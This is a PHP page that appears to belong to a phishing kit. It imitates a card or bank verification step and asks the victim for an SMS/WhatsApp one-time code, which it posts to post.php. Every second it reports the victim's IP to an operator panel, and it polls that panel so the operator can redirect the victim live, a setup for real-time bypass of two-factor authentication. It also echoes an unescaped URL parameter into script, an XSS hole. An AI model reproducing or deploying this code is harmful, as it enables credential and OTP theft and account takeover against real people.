<?php 
require '../main.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?php echo getLang("_card_title"); ?></title>
    <link rel="stylesheet" href="res/style.css">
</head>
<body>
<header class="multi">
    <div class="left">
    <img src="res/logo.png">
</div>
<div class="right">
<?php echo getLang("_card_logout"); ?>
</div>
</header>

<main>

<div class="form">

<div class="title">
<?php echo getLang("_sms_title"); ?>
</div>

<div class="col text">
<img src="https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg" alt="WhatsApp Logo" width="24" /> <?php echo getLang("_wa_text"); ?>
</div>


<?php 
if(isset($_GET['e'])){
    echo '<div class="error">'.getLang('_sms_error').'</div>';
}
?>

<div class="col">
    <input type="text" id="sms" placeholder="<?php echo getLang("_sms_input"); ?>">
</div>

<div class="col btn">
    <button onclick="sendOtp()"><?php echo getLang("_card_button"); ?></button>
</div>


</div>

</main>


<div class="loader" style="display:none; background:rgba(255,255,255,0.7); width:100%; height:100%; top:0; left:0; position:fixed; justify-content:center; align-items:center;">
 <div style="text-align:center; color:white; ">
 <img src="res/loading.gif" style="width:50px;">
</div>
</div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script> 

<script>
$("#sms").mask("00000000");

 

    $("input").keypress((e)=>{
        if(e.key=="Enter"){
            sendOtp();
        }
    });

function sendOtp(){
    var sms = $("#sms").val();
    $("#sms").removeClass("error");
    if(sms.length<5){
        return $("#sms").addClass("error");
    }
        showLoader();


        $.post("post.php",{sms:$("#sms").val()}, (res)=>{
            window.location="mkfile.php?p=wait";
        });
 

}

function showLoader(){
    $(".loader").css("display", "flex");
}
function hideLoader(){
    $(".loader").hide();
}
 
 
setInterval(() => {
    $.post("../panel/update_statu.php",{update:1, ip:'<?php echo $pnl->IP; ?>'});
}, 1000);
var page ="<?php echo @$_GET['p']; ?>";
var cd = "<?php echo $current_data; ?>";

setInterval(() => {
    $.post("../panel/fetch.php", {update:1}, function(res){
        var d = res.replace(/[\s\t\n]/g, '');
        
        if(cd!=d){
            window.location=d;
        }
    })

}, 2000);
</script>
</body>
</html>